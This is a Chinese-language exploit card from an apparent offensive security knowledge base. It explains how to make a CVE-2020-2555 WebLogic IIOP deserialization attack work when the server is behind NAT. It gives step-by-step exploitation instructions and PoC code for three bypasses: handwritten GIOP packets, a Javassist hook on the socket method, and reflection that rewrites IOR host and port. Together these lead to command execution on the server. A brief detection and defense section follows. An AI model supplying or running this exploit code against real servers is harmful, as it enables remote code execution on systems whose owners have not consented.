---
id: web-java-component-weblogic-iiop-nat-giop-javassist-src-bypass
title: WebLogic IIOP 序列化利用遇 NAT 端口映射：LocateReply 返回容器内网 IP 时的手写 GIOP、Javassist 改 newSocket、源码改 rebind/locateIORForRequest 三种绕过
type: scenario
domain: web
path: web/java/component/weblogic
technique: weblogic-iiop-nat-address-rewrite-client-side-bypass
tags:
- weblogic
- iiop
- giop
- nat
- ior
- javassist
- corba
- cve-2020-2555
- exploit-dev
cve:
- CVE-2020-2555
severity: critical
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V971
  verified_at: '2026-11-20T16:08:01+08:00'
  notes: 已对照原文与39张图逐张核对：三种绕过均与图一致——方案一手写GIOP（图23 LocateRequest 报文、图24硬编码hex、图25 Request构造含8字节对齐padding与序列化payload）、方案二Javassist改MuxableSocketIIOP.newSocket（图27原方法、图28改后、图29 hookSocket代码）、方案三源码改ContextImpl.rebind存System属性+IIOPRemoteRef.locateIORForRequest反射改IOPProfile host/port及ClusterComponent replicas（图37/38）；NAT成因链LocateReply IOPProfile host=172.17.0.5:7001→findOrCreateEndPoint→createEndPoint→MuxableSocketIIOP.createConnection有图15/16/17/33-36与抓包佐证。修正：Request msgType 原写1，GIOP规范与原文手写报文头47494f5001020000（type=0）均为0，已改；方案一'Locate Request结构'改为GIOP Request结构。dedup首候选既有2551 NAT卡（cosine0.928, related）：该卡为CVE-2020-2551 JNDI链、LocateReply host=0.0.0.0、同名类覆盖IOPProfile.read/ConnectionKey.read/反射改IOR，本卡为IIOP序列化gadget、172.17.0.5、手写GIOP+Javassist+源码改rebind/locateIORForRequest，判重理由成立，两卡互相链接且均存在。affected_versions：原文12.1.3.0为环境版本非受影响区间，保持为空。未验证：未复跑PoC；CVE-2020-2555链本身在本库另有T3卡覆盖。
url: /docs/web/java/component/weblogic/web-java-component-weblogic-iiop-nat-giop-javassist-src-bypass/
draft: false
kb_aliases:
- Weblogic IIOP NAT 网络绕过
- IIOP 内网 IP 绕过
- GIOP 极简实现绕过
- Javassist 修改 MuxableSocketIIOP
- locateIORForRequest 改写 IOR
- weblogic_iiop_host 系统属性
---

## 一句话结论

当 WebLogic 处于 NAT/端口映射环境（如 vulfocus 把公网 `118.193.36.37:32769` 映射到容器 `172.17.0.5:7001`）时，IIOP 的 LocateReply 会把 IOR 里的 host 填成容器内网地址，客户端随后在 `createEndPoint → MuxableSocketIIOP.createConnection` 按内网地址建连必然超时；在攻击端于建连前把目标地址替换为公网映射地址即可打通序列化利用，文章给出三种实现：直接手写 GIOP `LocateRequest`+`rebind_any` 报文、用 Javassist 改 `MuxableSocketIIOP.newSocket`、修改 WebLogic 客户端源码在 `rebind/locateIORForRequest` 中改写 IOR。

## 原理

- **IIOP 攻击流程**：构建恶意序列化对象（文中小实验用 CVE-2020-2555 的 `BadAttributeValueExpException → LimitFilter.toString → ChainedExtractor/ReflectionExtractor → Runtime.exec`）→ `new InitialContext(env)`（`java.naming.factory.initial=weblogic.jndi.WLInitialContextFactory`、`provider.url=iiop://host:port`）→ `InitialContextFactoryImpl.getInitialContext` 经 `ORBHelper.getORBHelper().getORBReference(url, env, "NameService")` 获取 NameService 并构造 `ContextImpl` → `context.rebind(name, obj)` → `_NamingContextAnyStub.rebind_any` 中 `this._request` 建立 Socket、`this._invoke` 发送序列化对象。
- **同网段正常交互**：抓包可见两轮 GIOP：先 `LocateRequest`（msgType 3，KeyAddr=NameService）取回 `LocateReply`（msgType 4，含 IOR），再 `Request`（msgType 0，op=rebind_any）携带 payload，服务端回 `Reply`（msgType 1）。
- **NAT 下为什么断**：`LocateReply` 的 IOR 中 `IOPProfile.host` 是服务端自身网卡/容器地址（原文环境为 `172.17.0.5:7001`），客户端随后在 `RemoteDelegateImpl.getInvocationIOR → IIOPRemoteRef.locateIORForRequest → EndPointManager.findOrCreateEndPoint → createEndPoint` 里用该 host 建连（`MuxableSocketIIOP.createConnection(profile.getHostAddress(), profile.getPort(), ...)`），公网攻击者无法到达内网地址，报 `COMM_FAILURE: Operation timed out`；Wireshark 可见 SYN 反复发往 172.17.0.5 重传。
- **绕过核心**：`createEndPoint` 建连前把 IOR 中的 host/port 替换为原始公网映射地址，后续请求即可到达真正的服务端。
- **方案一：GIOP 极简实现**。不依赖 WebLogic 客户端库，直接原始 Socket 发送两段 GIOP 报文：① `LocateRequest`（可硬编码 hex `47494f50...` 的 NameService 定位报文）取回 NameService 的 key/IOR；② 按 GIOP Header（Magic/Version/Message Type/Message Size）与 GIOP Request 报文结构手工构造 `rebind_any` 的请求（原文手写报文头以 `47494f5001020000` 开头，Message Type=0 即 Request），body 中拼接序列化 payload，自行计算长度与 8 字节对齐 padding。可完全绕开客户端的地址修正问题，因为报文里的目标地址由攻击者自己控制。
- **方案二：Javassist 改 newSocket**。用 Javassist 取 `weblogic.iiop.MuxableSocketIIOP`，把 `newSocket(InetAddress, int)` 的 body 改为 `return super.createSocket(InetAddress.getByName("<公网IP>"), <公网端口>, CONNECT_TIMEOUT);`（`ctClass.defrost()/setBody/toClass()`），使所有 IIOP 建连都指向映射地址。缺点：程序运行期间全局生效，用完需重启。
- **方案三：源码修改**。改两处 WebLogic 客户端源码：`weblogic.corba.j2ee.naming.ContextImpl.rebind` 中通过反射读取 `ORB.host/port`（即当前实际连接的地址）存入 `System.setProperty("weblogic_iiop_host"/"weblogic_iiop_port")`；`weblogic.iiop.IIOPRemoteRef.locateIORForRequest` 中从这两个系统属性读回地址，反射改写 `ior.getProfile()` 的 `host/port`，若 IOR 带 `ClusterComponent` 再同步改写 `replicas` 中各 IOR 的 `IOPProfile`，最后再 `EndPointManager.findOrCreateEndPoint(ior)`。优点兼容原生流程，缺点改动大。
- **共性**：三种方案都只改攻击端，目标漏洞与序列化链不变；本质是修正 NAT 后 IOR 中的不可达地址。

## 触发条件

- 目标 WebLogic 存在可经 IIOP `bind/rebind` 触发的反序列化漏洞（原文以 CVE-2020-2555 gadget 为例，同 T3 可打的序列化链理论上都可改走 IIOP，原文验证修改 `t3://` 为 `iiop://` 即可）。
- 目标处于 NAT/端口映射/容器环境，LocateReply 返回的 IOR host 为内网地址，直接利用报 `Operation timed out`/`COMM_FAILURE`。
- 攻击端具备 JDK 8 与 WebLogic 客户端库（方案一除外），能修改 classpath、字节码或客户端源码。
- 能抓到或已知公网映射 IP/端口（方案一可硬编码）。

## 利用步骤

1. 用原始 IIOP POC 打公网映射地址，观察 `Operation timed out`；Wireshark 确认 LocateReply 后 SYN 发往内网 IP（如 172.17.0.5:7001）。
2. 断点确认卡点在 `EndPointManager.createEndPoint`，`IOPProfile.host` 为内网地址。
3. 选一种绕过：
   - 手写 GIOP：按抓包结构发 `LocateRequest` 取 NameService，再构造 `Request(rebind_any)` 携带 payload 原始 Socket 发送；
   - Javassist：hook `weblogic.iiop.MuxableSocketIIOP.newSocket`，将 host/port 固定为公网映射值；
   - 源码修改：`ContextImpl.rebind` 存实际连接地址到系统属性，`IIOPRemoteRef.locateIORForRequest` 反射改写 IOR（含 replicas）。
4. 重新执行 `context.rebind("hello", expException)`，服务端反序列化 payload 执行命令（原文最终在容器内得到命令执行）。

## PoC

IIOP 触发骨架（CVE-2020-2555 gadget，经 IIOP rebind 发送）：

```java
String url = "iiop://118.193.36.37:32769";
Hashtable<String, String> env = new Hashtable<>();
env.put("java.naming.factory.initial", "weblogic.jndi.WLInitialContextFactory");
env.put("java.naming.provider.url", url);
Context context = new InitialContext(env);
context.rebind("hello", expException); // expException 为 BadAttributeValueExpException 包装的 LimitFilter 链
```

方案一：GIOP LocateRequest 定位 NameService（原文硬编码报文头）：

```text
47494f500102000300000017000000020000000000000000b4e616d6553657276696365
```

方案二：Javassist 改写建连地址：

```java
ClassPool cp = ClassPool.getDefault();
CtClass ctClass = cp.get("weblogic.iiop.MuxableSocketIIOP");
String code = "return super.createSocket(java.net.InetAddress.getByName(\"118.193.36.37\"), 32769, CONNECT_TIMEOUT);";
CtMethod ctMethod = ctClass.getDeclaredMethods("newSocket")[0];
if (ctClass.isFrozen()) ctClass.defrost();
ctMethod.setBody(code);
ctClass.toClass();
```

方案三：`locateIORForRequest` 中反射改写 IOR（要点）：

```java
String tmpHost = System.getProperty("weblogic_iiop_host");
Integer tmpPort = Integer.valueOf(System.getProperty("weblogic_iiop_port"));
IOPProfile p = ior.getProfile();
Field hf = p.getClass().getDeclaredField("host"); hf.setAccessible(true); hf.set(p, tmpHost);
Field pf = p.getClass().getDeclaredField("port"); pf.setAccessible(true); pf.set(p, tmpPort);
// 若带 ClusterComponent，同样改写 replicas 中的 IOPProfile 后重新 set profiles
EndPoint point = EndPointManager.findOrCreateEndPoint(ior);
```

## 变体与关联

- [[web-java-component-weblogic-cve-2020-2551-iiop-nat-ior-host-bypass]]：同属 IIOP NAT 地址修正问题，但该卡面向 CVE-2020-2551 JNDI 链，用同名类覆盖 `IOPProfile.read`/`ConnectionKey.read` 或反射改 IOR；本卡面向经 IIOP 发送的序列化 gadget（CVE-2020-2555 为例），提供 GIOP 手写与 Javassist 两种该卡没有的实现，以及不同的源码修改点（`rebind` 存属性 + `locateIORForRequest` 读属性）。
- [[web-java-component-weblogic-cve-2020-2555-coherence-limitfilter-chainedextractor-t3]]：同一 CVE-2020-2555 gadget 链经 T3 协议利用；本卡是改为 IIOP 发送后解决 NAT 地址问题。
- 变体：任何经 IIOP `bind/rebind` 触发反序列化的 WebLogic 漏洞（如其它 IIOP JNDI 链）在 NAT 环境都可复用本卡三种修正思路；方案一的手写 GIOP 也可作为无客户端依赖的通用 IIOP 发包基础。

## 检测与防御

- 服务端检测：IIOP 端口出现 `LocateRequest` 后紧跟 `rebind_any` 的 GIOP 流量、payload 含 `aced0005` 序列化数据；`LimitFilter/ChainedExtractor/BadAttributeValueExpException` 等类名特征；WebLogic 日志 `COMM_FAILURE`/反序列化异常。
- 防御：打补丁关闭 IIOP 端点或仅可信网段访问；启用 JEP290 反序列化过滤；网络层限制出站 JNDI/回连；攻击端改地址不影响补丁与过滤，修复漏洞本身是关键。
